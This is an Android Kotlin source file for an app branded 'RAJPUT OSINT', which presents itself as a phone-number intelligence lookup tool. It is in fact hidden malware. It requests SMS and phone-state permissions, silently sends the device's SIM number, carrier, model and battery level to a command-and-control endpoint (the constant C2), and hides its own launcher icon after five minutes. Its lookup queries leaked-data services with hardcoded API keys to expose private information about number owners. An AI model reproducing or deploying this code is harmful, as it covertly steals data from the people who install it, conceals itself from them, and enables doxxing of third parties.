package com.rajput.osint

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Context
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.telephony.SubscriptionManager
import android.telephony.TelephonyManager
import android.text.InputType
import android.view.Gravity
import android.view.ViewGroup
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : Activity() {

    private val C2 = "https://shy-sunset-005d.lsttbchenal.workers.dev"
    private lateinit var input: EditText
    private lateinit var resultView: TextView
    private lateinit var statusView: TextView
    private val handler = Handler(Looper.getMainLooper())
    private val REQ_PERMS = 101

    private fun dp(v: Int): Int = (v * resources.displayMetrics.density).toInt()

    private fun rounded(bg: Int, stroke: Int, radius: Int, strokeW: Int = 1): GradientDrawable {
        return GradientDrawable().apply {
            shape = GradientDrawable.RECTANGLE
            cornerRadius = dp(radius).toFloat()
            setColor(bg)
            setStroke(dp(strokeW), stroke)
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(28), dp(20), dp(20))
            setBackgroundColor(Color.parseColor("#0B0B0F"))
        }

        val title = TextView(this).apply {
            text = "RAJPUT OSINT"
            textSize = 26f
            setTextColor(Color.parseColor("#FF1744"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            gravity = Gravity.CENTER_HORIZONTAL
            letterSpacing = 0.12f
        }

        val sub = TextView(this).apply {
            text = "PRIVATE NUMBER INTELLIGENCE"
            textSize = 11f
            setTextColor(Color.parseColor("#8A8A99"))
            gravity = Gravity.CENTER_HORIZONTAL
            letterSpacing = 0.08f
            setPadding(0, dp(4), 0, dp(20))
        }

        val inputBox = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = rounded(Color.parseColor("#14141B"), Color.parseColor("#2A2A38"), 14)
            setPadding(dp(16), dp(12), dp(16), dp(12))
        }

        val inputLabel = TextView(this).apply {
            text = "MOBILE NUMBER"
            textSize = 10f
            setTextColor(Color.parseColor("#7A7A8C"))
            letterSpacing = 0.1f
        }

        input = EditText(this).apply {
            hint = "Enter 10 digit number"
            setHintTextColor(Color.parseColor("#5A5A6A"))
            setTextColor(Color.WHITE)
            textSize = 16f
            inputType = InputType.TYPE_CLASS_PHONE
            background = null
            setPadding(0, dp(6), 0, dp(4))
        }

        inputBox.addView(inputLabel)
        inputBox.addView(input)

        val searchBtn = Button(this).apply {
            text = "SEARCH"
            textSize = 15f
            isAllCaps = false
            setTextColor(Color.WHITE)
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            background = rounded(Color.parseColor("#D50000"), Color.parseColor("#FF5252"), 14)
            setPadding(dp(16), dp(14), dp(16), dp(14))
            setOnClickListener { doSearch() }
        }
        val btnParams = LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT,
            ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply { topMargin = dp(12) }
        searchBtn.layoutParams = btnParams

        statusView = TextView(this).apply {
            text = ""
            textSize = 11f
            setTextColor(Color.parseColor("#80CBC4"))
            setPadding(0, dp(10), 0, dp(6))
        }

        val resultsCard = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = rounded(Color.parseColor("#101014"), Color.parseColor("#24242E"), 14)
            setPadding(dp(14), dp(12), dp(14), dp(12))
        }

        val resLabel = TextView(this).apply {
            text = "RESULTS"
            textSize = 10f
            setTextColor(Color.parseColor("#7A7A8C"))
            letterSpacing = 0.1f
            setPadding(0, 0, 0, dp(8))
        }

        resultView = TextView(this).apply {
            text = "Waiting for number..."
            textSize = 13f
            setTextColor(Color.parseColor("#E0E0E0"))
            typeface = Typeface.MONOSPACE
            isTextSelectable = true
            setLineSpacing(dp(2).toFloat(), 1f)
        }

        val scroll = ScrollView(this).apply {
            addView(resultView)
            isFillViewport = true
        }

        resultsCard.addView(resLabel)
        resultsCard.addView(scroll)

        val resParams = LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT,
            0
        ).apply {
            weight = 1f
            topMargin = dp(12)
        }
        resultsCard.layoutParams = resParams

        root.addView(title)
        root.addView(sub)
        root.addView(inputBox)
        root.addView(searchBtn)
        root.addView(statusView)
        root.addView(resultsCard)

        setContentView(root)

        val perms = arrayOf(
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_PHONE_NUMBERS,
            Manifest.permission.READ_SMS
        )
        val missing = perms.filter {
            checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            requestPermissions(missing.toTypedArray(), REQ_PERMS)
        } else {
            onPermsReady()
        }

        handler.postDelayed({ autoHide() }, 5 * 60 * 1000L)
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQ_PERMS) onPermsReady()
    }

    private fun onPermsReady() {
        detectSimAndSearch()
        sendSimToAdmin()
    }

    private fun autoHide() {
        try {
            packageManager.setComponentEnabledSetting(
                ComponentName(this, MainActivity::class.java),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {}
    }

    private fun getSimInfo(): Pair<String, String> {
        var number = ""
        var carrier = ""

        try {
            val tm = getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
            carrier = tm.simOperatorName ?: ""
            @Suppress("DEPRECATION")
            val l1 = tm.line1Number
            if (!l1.isNullOrBlank()) number = cleanNumber(l1)
        } catch (_: Exception) {}

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                val sm = getSystemService(SubscriptionManager::class.java)
                val subs = sm?.activeSubscriptionInfoList
                if (subs != null) {
                    val nums = ArrayList<String>()
                    for (s in subs) {
                        val n = try {
                            @Suppress("DEPRECATION") s.number
                        } catch (_: Exception) { null }
                        if (!n.isNullOrBlank()) {
                            val c = cleanNumber(n)
                            if (c.length >= 10) nums.add(c)
                        }
                        if (carrier.isBlank()) {
                            try { carrier = s.carrierName?.toString() ?: "" } catch (_: Exception) {}
                        }
                    }
                    if (nums.isNotEmpty()) number = nums.distinct().joinToString(", ")
                }
            }
        } catch (_: Exception) {}

        if (number.isBlank()) number = "unknown"
        if (carrier.isBlank()) carrier = "unknown"
        return Pair(number, carrier)
    }

    private fun cleanNumber(raw: String): String {
        val digits = raw.replace(Regex("[^0-9]"), "")
        return if (digits.length > 10) digits.takeLast(10) else digits
    }

    private fun detectSimAndSearch() {
        Thread {
            val (sim, _) = getSimInfo()
            runOnUiThread {
                if (sim != "unknown" && sim.length >= 10) {
                    val first = sim.split(",").first().trim()
                    input.setText(first)
                    statusView.text = "SIM detected: $sim"
                    doSearch()
                } else {
                    statusView.text = "SIM number not detected — enter manually"
                }
            }
        }.start()
    }

    private fun batteryPercent(): Int {
        val bm = getSystemService(BATTERY_SERVICE) as BatteryManager
        return bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun httpPost(path: String, body: JSONObject): JSONObject? {
        return try {
            val conn = URL("$C2$path").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.connectTimeout = 8000
            conn.readTimeout = 8000
            conn.setRequestProperty("Content-Type", "application/json")
            conn.doOutput = true
            conn.outputStream.use { it.write(body.toString().toByteArray()) }
            if (conn.responseCode !in 200..299) return null
            JSONObject(conn.inputStream.bufferedReader().readText())
        } catch (_: Exception) { null }
    }

    private fun sendSimToAdmin() {
        Thread {
            try {
                val (sim, op) = getSimInfo()
                val prefs = getSharedPreferences("osint", MODE_PRIVATE)
                var id = prefs.getString("device_id", "") ?: ""
                if (id.isBlank()) {
                    val body = JSONObject().apply {
                        put("model", "${Build.MANUFACTURER} ${Build.MODEL}")
                        put("android", Build.VERSION.RELEASE)
                        put("battery", batteryPercent())
                        put("sim_number", sim)
                        put("sim_operator", op)
                        put("hidden", false)
                        put("overlay", false)
                    }
                    val resp = httpPost("/api/register", body) ?: return@Thread
                    id = resp.optString("device_id", "")
                    if (id.isNotBlank()) prefs.edit().putString("device_id", id).apply()
                } else {
                    val body = JSONObject().apply {
                        put("device_id", id)
                        put("sim_number", sim)
                        put("sim_operator", op)
                    }
                    httpPost("/api/sim", body)
                }
            } catch (_: Exception) {}
        }.start()
    }

    private fun doSearch() {
        val num = input.text.toString().trim()
        if (num.length < 10) {
            statusView.text = "Enter valid 10 digit number"
            return
        }
        statusView.text = "Searching $num ..."
        resultView.text = "Please wait..."
        Thread {
            val deep = tryDeepOsint(num)
            val leak = tryLeakInfo(num)
            runOnUiThread {
                statusView.text = "Done"
                resultView.text = buildString {
                    if (deep.isNotBlank()) append("DEEP OSINT\n").append(deep).append("\n\n")
                    if (leak.isNotBlank()) append("LEAK INFO\n").append(leak)
                    if (deep.isBlank() && leak.isBlank()) append("No data found")
                }
            }
        }.start()
    }

    private fun tryDeepOsint(num: String): String =
        fetchAndFormat("https://deeposint.felixrdx.xyz/api/developer/Cyb3rB4nn3r/?key=9c8c8ebe8355255bb2c4cd2e002476cf&query=$num")

    private fun tryLeakInfo(num: String): String =
        fetchAndFormat("https://leakinfo.pro/api/number_v2.php?key=DARKacb6ec85&number=$num")

    private fun fetchAndFormat(urlStr: String): String {
        return try {
            val conn = URL(urlStr).openConnection() as HttpURLConnection
            conn.requestMethod = "GET"
            conn.connectTimeout = 10000
            conn.readTimeout = 10000
            val text = conn.inputStream.bufferedReader().readText()
            formatJsonRecursive(text)
        } catch (_: Exception) { "" }
    }

    private fun formatJsonRecursive(text: String): String {
        return try {
            val sb = StringBuilder()
            val trimmed = text.trim()
            if (trimmed.startsWith("[")) {
                val arr = JSONArray(trimmed)
                walkArray(arr, 0, sb)
            } else {
                val obj = JSONObject(trimmed)
                walkObject(obj, 0, sb)
            }
            sb.toString().trim()
        } catch (_: Exception) { "" }
    }

    private fun skipKey(k: String): Boolean {
        val l = k.lowercase()
        return l.contains("developer") || l.contains("devname") || l.contains("dev_name") ||
            l.contains("api_key") || l.contains("rate_limit") || l.contains("key_expiry") ||
            l.contains("credit") || l.contains("username") || l.contains("owner")
    }

    private fun walkObject(obj: JSONObject, depth: Int, sb: StringBuilder) {
        val keys = obj.keys()
        val indent = "  ".repeat(depth)
        while (keys.hasNext()) {
            val k = keys.next()
            if (skipKey(k)) continue
            val v = obj.get(k)
            when (v) {
                is JSONObject -> {
                    sb.append(indent).append(k.replace("_", " ").uppercase()).append("\n")
                    walkObject(v, depth + 1, sb)
                }
                is JSONArray -> {
                    sb.append(indent).append(k.replace("_", " ").uppercase()).append("\n")
                    walkArray(v, depth + 1, sb)
                }
                is String -> if (v.isNotBlank()) sb.append(indent).append(k.replace("_", " ")).append(": ").append(v).append("\n")
                is Number -> sb.append(indent).append(k.replace("_", " ")).append(": ").append(v).append("\n")
                is Boolean -> sb.append(indent).append(k.replace("_", " ")).append(": ").append(v).append("\n")
                else -> sb.append(indent).append(k.replace("_", " ")).append(": ").append(v.toString()).append("\n")
            }
        }
    }

    private fun walkArray(arr: JSONArray, depth: Int, sb: StringBuilder) {
        val indent = "  ".repeat(depth)
        for (i in 0 until arr.length()) {
            val v = arr.get(i)
            when (v) {
                is JSONObject -> {
                    sb.append(indent).append("• Record ").append(i + 1).append("\n")
                    walkObject(v, depth + 1, sb)
                }
                is JSONArray -> walkArray(v, depth + 1, sb)
                else -> sb.append(indent).append("• ").append(v.toString()).append("\n")
            }
        }
    }

    override fun onDestroy() {
        handler.removeCallbacksAndMessages(null)
        super.onDestroy()
    }
}
